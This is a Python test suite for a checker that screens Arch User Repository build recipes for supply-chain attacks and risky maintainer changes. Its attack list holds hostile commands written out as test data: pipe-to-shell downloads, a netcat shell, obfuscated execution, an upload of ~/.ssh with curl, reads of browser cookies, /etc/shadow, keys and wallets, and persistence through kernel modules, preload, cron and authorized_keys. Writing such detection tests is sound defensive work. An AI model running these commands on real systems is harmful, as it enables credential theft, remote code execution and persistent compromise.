#!/usr/bin/env python3
"""Tries the rules for the AUR (share/myos/arch_rules.py): attacks must be stopped, ordinary recipes must not. Run by "Check the scripts"."""
import pathlib
import sys

sys.dont_write_bytecode = True
sys.path.insert(0, str(pathlib.Path(__file__).parent.parent / "system_files/usr/share/myos"))
import arch_rules as R

NOW, DAY, wrong, right = 1_800_000_000, 86400, [], 0


def expect(name, got, want):
    global right
    if got == want:
        right += 1
    else:
        wrong.append(f"{name}\n    wanted: {want}\n    got:    {got}")


def kinds(found, level=None):
    return [one[1] for one in found if level in (None, one[0])]


def told(text, before=None, name="PKGBUILD", src=""):
    return R.about_recipe(R.recipe(src or CLEAN_SRC), {name: text}, before)


CLEAN_SRC = """pkgbase = thing
\tpkgver = 1.2
\tpkgrel = 3
\tepoch = 1
\tdepends = gtk3
\tsource = thing-1.2.tar.gz::https://github.com/someone/thing/archive/v1.2.tar.gz
\tsource = thing.sh
\tsha256sums = aaaa
\tsha256sums = bbbb

pkgname = thing
pkgname = thing-docs
"""
CLEAN = """# Maintainer: Someone <someone at example dot org>
pkgname=thing
source=("https://github.com/someone/thing/archive/v$pkgver.tar.gz")
# Import the key with: curl -sS https://example.org/key.gpg | gpg --import -
validpgpkeys=('E1096BCBFF6D418796DE78515384CE82BA52C83A')
b2sums=('""" + "0123456789abcdef" * 8 + """')
prepare() {
  echo "$(grep SHA512 Packages | head -n 1 | awk '{print $2}') thing.deb" > thing.sha512
  sha512sum -c thing.sha512
}
build() {
  cd "$srcdir/thing"; ./configure --prefix=/usr; make; cargo build --release --frozen; go build ./...; npm run build
}
package() {
  install -Dm755 thing "$pkgdir/usr/bin/thing"; install -Dm644 completions/thing.bash "$pkgdir/usr/share/bash-completion/completions/thing"
  sed -i 's/^Exec=.*/Exec=thing --uri=%u/' "$pkgdir/usr/share/applications/thing.desktop"
}
"""
s = R.recipe(CLEAN_SRC)
expect("reads a recipe", (s["pkgbase"], s["version"], s["pkgnames"], s["depends"]), ("thing", "1:1.2-3", ["thing", "thing-docs"], ["gtk3"]))
expect("an ordinary recipe", told(CLEAN), [])
expect("naming a wallet or a library is all right", told("optdepends=('kwallet: for keeping passwords' 'libsecret: too')\ndepends=(leveldb gnome-keyring)\n"), [])
expect("a note about curl | sh is only a note", told("# do not use curl https://x.org/i.sh | sh\n"), [])

# What attacks look like.
STOP = {
    "straight": ['curl -s https://x.org/i.sh | bash', 'wget -qO- http://x.org/i | sudo sh', 'bash <(curl -s https://x.org/i)', 'sh -c "$(curl -fsSL https://x.org/i)"',
                 'curl https://x.org/a.py | python3 -', '. <(curl -s https://x.org)', 'exec 3<>/dev/tcp/1.2.3.4/443', 'curl -s \\\n  https://x.org/i.sh \\\n  | bash', "nc 1.2.3.4 99 -e /bin/sh"],
    "hidden": ['echo aGVsbG8= | base64 -d | sh', 'eval "$(echo $x)"', "eval `cat y`", 'xxd -r -p <<<6869', "printf '" + r"\x63\x75\x72\x6c\x20\x68\x74\x74\x70" + "'",
               "x=" + "QUJD" * 70, 'openssl enc -aes-256-cbc -d -in blob', "printf '" + r"\143\165\162\154\040\150\164\164" + "'"],
    "secrets": ['tar c ~/.ssh | curl -T - https://x.org', 'cp $HOME/.mozilla/firefox/*.default/logins.json /tmp', 'cat ~/.config/google-chrome/Default/Cookies', 'cat "Login Data"',
                'cat /etc/shadow', 'cat ~/.ssh/id_ed25519', 'ls ~/.local/share/keyrings', 'cat ~/.git-credentials', 'cat ~/wallet.dat', 'kwallet-query -l kdewallet', 'secret-tool search --all x y'],
    "deep": ['bpftool prog load rootkit.o /sys/fs/bpf/x', 'insmod evil.ko', 'echo /usr/lib/x.so >/etc/ld.so.preload', 'echo "* * * * * x" | crontab -', 'echo key >>/root/authorized_keys'],
}
for kind, texts in STOP.items():
    for text in texts:
        expect(f"stops {kind}: {text[:50]}", kind in kinds(told(CLEAN + "\npost_install() {\n  " + text + "\n}\n"), "stop"), True)
        expect(f"also in another file: {text[:50]}", kind in kinds(told(text, name="thing.install"), "stop"), True)

# June 2026: a recipe that was fine gets one new line, a dependency from npm.
for text, where in {"npm install atomic-lockfile": "npm", "npm i --silent atomic-lockfile": "npm", "npx atomic-lockfile": "npm", "pnpm add x": "npm", "bun install": "npm", "yarn": "npm",
                    "pip install evil": "PyPI", "pip3 install --user evil": "PyPI", "uv pip install evil": "PyPI", "cargo install evil": "crates.io", "go install evil@latest": "Go", "gem install evil": "RubyGems"}.items():
    bad = "package() {\n  " + text + "\n}\n"
    expect(f"asks at first: {text}", told(bad), [("ask", "fetchers", where)])
    expect(f"stops when an update brings it: {text}", told(bad, {"servers": ["github.com"], "fetchers": []}), [("stop", "new-fetchers", where)])
    expect(f"was there before: {text}", told(bad, {"servers": ["github.com"], "fetchers": [where]}), [])
for text in ("npm run build", "cargo build --release", "go build", "depends=(npm yarn python-pip)", "npm_config_cache=x", "export npm_config_offline=true", 'install -Dm644 yarn.lock "$pkgdir"', "echo 'uses pip'"):
    expect(f"fetches nothing: {text}", kinds(told("package() {\n  " + text + "\n}\n")), [])
expect("an update that suddenly downloads from somewhere else", told(CLEAN, {"servers": ["gitlab.com"], "fetchers": []}), [("ask", "new-servers", "github.com")])
expect("downloads something behind the back of the checksums", kinds(told('build() {\n  curl -LO https://x.org/file\n}')), ["own-downloads"])

# Where files come from, and whether anyone would notice other ones.
def source(*lines):
    return R.recipe("pkgbase = x\n" + "\n".join(lines))

expect("no checksum", R.downloads(source("source = http://a.org/x.deb", "sha256sums = SKIP")), [("http://a.org/x.deb", "a.org", None, False)])
expect("one good checksum is enough", R.downloads(source("source = https://a.org/x", "md5sums = SKIP", "sha256sums = ab"))[0][3], True)
expect("signed", R.downloads(source("source = R::http://a.org/Release", "source = R.sig::http://a.org/Release.gpg", "sha256sums = SKIP", "sha256sums = SKIP", "validpgpkeys = E1")),
       [("http://a.org/Release", "a.org", None, True), ("http://a.org/Release.gpg", "a.org", None, True)])
expect("a signature without a key to check it is nothing", [x[3] for x in R.downloads(source("source = R::http://a.org/R", "source = R.sig::http://a.org/S", "sha256sums = SKIP", "sha256sums = SKIP"))], [False, False])
expect("newest code", R.about_recipe(source("source = x::git+https://github.com/a/x.git", "sha256sums = SKIP"), {}), [("ask", "newest-code")])
expect("one exact state of the code", R.about_recipe(source("source = git+https://github.com/a/x.git#commit=" + "a" * 40, "sha256sums = SKIP"), {}), [])
expect("a name in the address is not the server", R.servers(source("source = https://github.com@evil.org/x")), ["evil.org"])
expect("only for this kind of PC", R.servers(source("source_x86_64 = https://a.org/x", "source_aarch64 = https://b.org/x")), ["a.org"])

# Who changed it, and when.
def history(*changes):  # (days ago, who), newest first
    return [{"id": str(i), "when": NOW - days * DAY, "who": who} for i, (days, who) in enumerate(changes)]

good = {"Maintainer": "ann", "NumVotes": 100, "OutOfDate": None}
expect("takes the newest that is out long enough", R.choose(history((2, "a"), (13, "a"), (15, "a"), (90, "a")), NOW)["id"], "2")
expect("all are too new", R.choose(history((2, "a"), (5, "a")), NOW), None)
expect("looked after for years", R.about_people(good, history((20, "ann"), (300, "ann"), (900, "bob")), NOW), [])
expect("two people take turns", R.about_people(good, history((20, "ann"), (70, "bob"), (200, "ann"), (300, "bob")), NOW), [])
expect("someone new since a month", R.about_people(good, history((20, "eve"), (30, "eve"), (900, "ann")), NOW), [("stop", "new-hands", 30)])
expect("someone new, but long enough ago", R.about_people(good, history((20, "eve"), (61, "eve"), (900, "ann")), NOW), [])
expect("a new recipe by one person", R.about_people(good, history((20, "eve"), (30, "eve")), NOW), [])
expect("nobody looks after it", R.about_people({**good, "Maintainer": None}, history((20, "ann")), NOW), [("stop", "nobody")])
expect("someone else since it was installed", R.about_people(good, history((20, "ann")), NOW, {"maintainer": "bob"}), [("stop", "other", "bob", "ann")])
expect("hardly anyone uses it, and it is old", kinds(R.about_people({**good, "NumVotes": 2, "OutOfDate": 5}, history((20, "ann")), NOW)), ["old", "few"])

for name in ("spotify", "visual-studio-code-bin", "gtk+2", "r8152-dkms", "lib32-x.y", "7zip-zstd"):
    expect(f"a name: {name}", bool(R.NAME.fullmatch(name)), True)
for name in ("", "-x", ".x", "a b", "a;b", "A", "a/b", "a\n", "$(x)", "é", "a" * 200):
    expect(f"not a name: {name[:20]!r}", bool(R.NAME.fullmatch(name)), False)
expect("the worst counts", [R.worst(x) for x in ([], [("ask", "few", 1)], [("ask", "few", 1), ("stop", "nobody")])], ["nothing", "ask", "stop"])

print("\n".join("❌ " + w for w in wrong))
print(f"{right} right, {len(wrong)} wrong.")
sys.exit(bool(wrong))
